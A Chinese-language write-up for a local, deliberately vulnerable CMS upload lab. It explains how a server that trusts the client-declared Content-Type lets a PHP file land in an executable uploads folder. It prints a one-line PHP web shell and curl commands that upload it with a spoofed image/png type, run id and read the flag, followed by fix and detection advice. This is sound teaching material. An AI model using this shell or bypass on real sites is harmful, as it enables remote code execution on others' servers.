# WriteUp · 第 01 关 Folio CMS 媒体库

> 本文件是设计说明与解题记录，不进题面。玩家可见页面由 `docs/conventions.md` 第 2 条约束。

## 1. 关卡信息

| 项 | 值 |
|---|---|
| 系统 | Folio CMS（内容管理系统） |
| 关卡 | 01 媒体库 |
| 栈 | PHP 8.3.35 / Apache 2.4.69（Debian bookworm） |
| 镜像 | `upload-labs-next/folio-01:1` |
| 端口 | 容器 80，宿主 127.0.0.1:8081 |
| flag | 容器内 `/flag`，按 `PALA_FLAG`、`FLAG`、`LAB_FLAG` 的顺序读取启动时注入的值，权限 444 |
| 目录 | `systems/folio-cms/levels/01-media-library/` |

## 2. 环境与启动

```bash
cd systems/folio-cms/levels/01-media-library
LAB_FLAG="flag{local_$(openssl rand -hex 16)}" docker compose -f docker/docker-compose.yaml up -d --build
curl -fsS http://127.0.0.1:8081/healthz.php
```

基座镜像 `docker.m.daocloud.io/library/php:8.3.35-apache`（本机已有）。构建上下文为 `systems/folio-cms`，共用 `shell/` 布局。

## 3. 业务链路

1. `/`（`dashboard.php`，DirectoryIndex 已改为 dashboard.php）— 站点状态、最近上传、快捷入口。
2. `/index.php` — 媒体库。网格视图，每格显示缩略图、文件名、「查看」链接；顶部可按文件名搜索；上传成功后顶部出现「「x.png」已添加到媒体库。」提示。
3. `/media-new.php` — 添加新媒体。拖拽区 + 文件选择 + 上传按钮，页面加载 `/_folio/assets/admin.js` 做客户端校验。
4. `POST /upload.php` — 服务端接收文件，校验后落盘 `uploads/`，302 回媒体库。

客户端校验（`shell/assets/admin.js`）：扩展名必须属于 `jpg/jpeg/png/gif/webp`，否则清空 file input 并提示「仅支持 JPG / PNG / GIF / WebP 格式的图片」。这道闸门只存在于浏览器。

## 4. 相关源码

服务端校验（`src/upload.php`）：

```php
const MAX_BYTES = 5 * 1024 * 1024;
const ALLOWED_MIME = ['image/jpeg', 'image/png', 'image/gif', 'image/webp'];
...
$mime = (string)$file['type'];
if (!in_array($mime, ALLOWED_MIME, true)) {
    back('error=type');
}
$name = basename($file['name']);
$target = __DIR__ . '/uploads/' . $name;
move_uploaded_file($file['tmp_name'], $target);
```

## 5. 根因

服务端把 `$_FILES['file']['type']` 当作类型判定依据。这个值就是 multipart 分段头里的 `Content-Type`，由客户端自己填写，服务端从未验证过文件内容。同时文件名取 `basename($_FILES['name'])` 原样保存，扩展名不被改写。两条叠加：任意内容 + 任意扩展名都能落进 `uploads/`，而 `uploads/` 位于 `DocumentRoot` 下，Apache 对 `.php` 用 mod_php 执行。

一句话：**校验的是声明，落盘的是原文；声明可改，原文可执行。**

## 6. 复现步骤

### 5.1 正常上传（建立基线）

```bash
curl -i -F "file=@src/seed/hero-banner.png" http://127.0.0.1:8081/upload.php
# HTTP/1.1 302 Found
# Location: /index.php?uploaded=hero-banner.png
```

媒体库中可见 `hero-banner.png`，`/uploads/hero-banner.png` 返回 `Content-Type: image/png`。

### 5.2 构造文件并改声明

```bash
cat > poc.php <<'PHP'
<?php echo "RCE:" . shell_exec($_REQUEST['c'] ?? 'id'); ?>
PHP

curl -i -F "file=@poc.php;type=image/png;filename=poc.php" http://127.0.0.1:8081/upload.php
# HTTP/1.1 302 Found
# Server: Apache/2.4.69 (Debian)
# X-Powered-By: PHP/8.3.35
# Location: /index.php?uploaded=poc.php
```

要点：`type=image/png` 覆盖分段头里的 `Content-Type`，`filename=poc.php` 让落盘名保持 `.php`。前端那道闸门不参与，因为请求不是浏览器发出的。

### 5.3 执行

```bash
curl -sS 'http://127.0.0.1:8081/uploads/poc.php?c=id'
# RCE:uid=33(www-data) gid=33(www-data) groups=33(www-data)

curl -sS 'http://127.0.0.1:8081/uploads/poc.php?c=cat%20/flag'
# RCE:flag{...}
```

### 5.4 浏览器路径（同样可达）

添加新媒体页选择 `poc.php` 会立即被前端拦下（提示格式不支持）。改用开发者工具修改已构造的请求，或直接用上面两条 curl，效果一致。这正是本关要教的分离：**前端提示属于产品体验，服务端判定才是安全边界。**

### 5.5 反例（服务端确实会拒绝）

```bash
curl -i -F "file=@poc.php;type=text/x-php;filename=nope.php" http://127.0.0.1:8081/upload.php
# HTTP/1.1 302 Found
# Location: /index.php?error=type
curl -o /dev/null -w '%{http_code}\n' http://127.0.0.1:8081/uploads/nope.php   # 404
```

拒绝文案是「文件类型不受支持，请上传图片文件。」，不提 MIME、不提请求头，不构成提示。

## 7. flag 获取与验证

`checks/solve.sh` 覆盖 23 项断言，全部通过：

| 段 | 覆盖 |
|---|---|
| [1] 正常业务 | 合法 PNG 上传 302、提示、列表可见、原图可访问且类型正确 |
| [2] 前端闸门 | 页面加载 admin.js、白名单、用户可见提示、不合规清空 |
| [3] 预期解 | 改声明上传 302、列表可见、脚本执行读到 flag |
| [4] 反例 | 非图片声明被拒、未落盘（404）、列表无残留 |
| [5] 无剧透 | 5 个页面 + 错误页扫描机制关键词、错误提示不暴露依据 |
| [6] 重置 | `down -v` 后重跑仍拿到 flag |

复跑：

```bash
bash systems/folio-cms/levels/01-media-library/checks/solve.sh
```

## 8. 修复建议

1. 用内容判定类型：`finfo_file(finfo_open(FILEINFO_MIME_TYPE), $tmp)`，白名单比对的是真实类型，不是 `$_FILES['type']`。
2. 扩展名白名单由服务端决定，并重命名文件（`hash('sha256', ...) . '.png'`），不使用用户文件名。
3. 上传目录禁止执行：Apache 侧 `<Directory uploads> php_admin_flag engine off </Directory>`，或 `.htaccess` 里 `php_flag engine off`。
4. 存储与 Web 根分离：文件写入 `/var/lib/folio-media`，由受控脚本按 ID 输出，`DocumentRoot` 下不落用户文件。
5. 尺寸与像素校验（`getimagesize`）作为二次约束，不能作为唯一约束。

## 9. 与真实来源的差异声明

- 参考：upload-labs Pass-01（前端 JS 拦扩展名）与 Pass-02（服务端只校验 Content-Type）。本关把两者合并进一个真实 CMS 业务场景，使它能作为一个连续的业务系统出现。
- 界面锚点是 WordPress 6.x 后台（`docs/evidence/wordpress-admin.md`）：只对齐信息架构与视觉语言，代码、文案、品牌全部原创，不使用 WordPress 商标与素材。
- 本关不含任何 CVE，不声称复现真实产品漏洞。
- 报告里「2019 年前端校验 + 仅 Content-Type」的年代标注未被独立核实，本关按机制实现，不按年份叙事。

## 10. 检测与防御视角

- 观察 `uploads/` 目录出现非图片扩展名的落盘记录。
- 比对上传请求的分段 `Content-Type` 与文件魔数（`file` / YARA）。
- 监控上传目录下的 5xx→200 变化与首次访问来源。
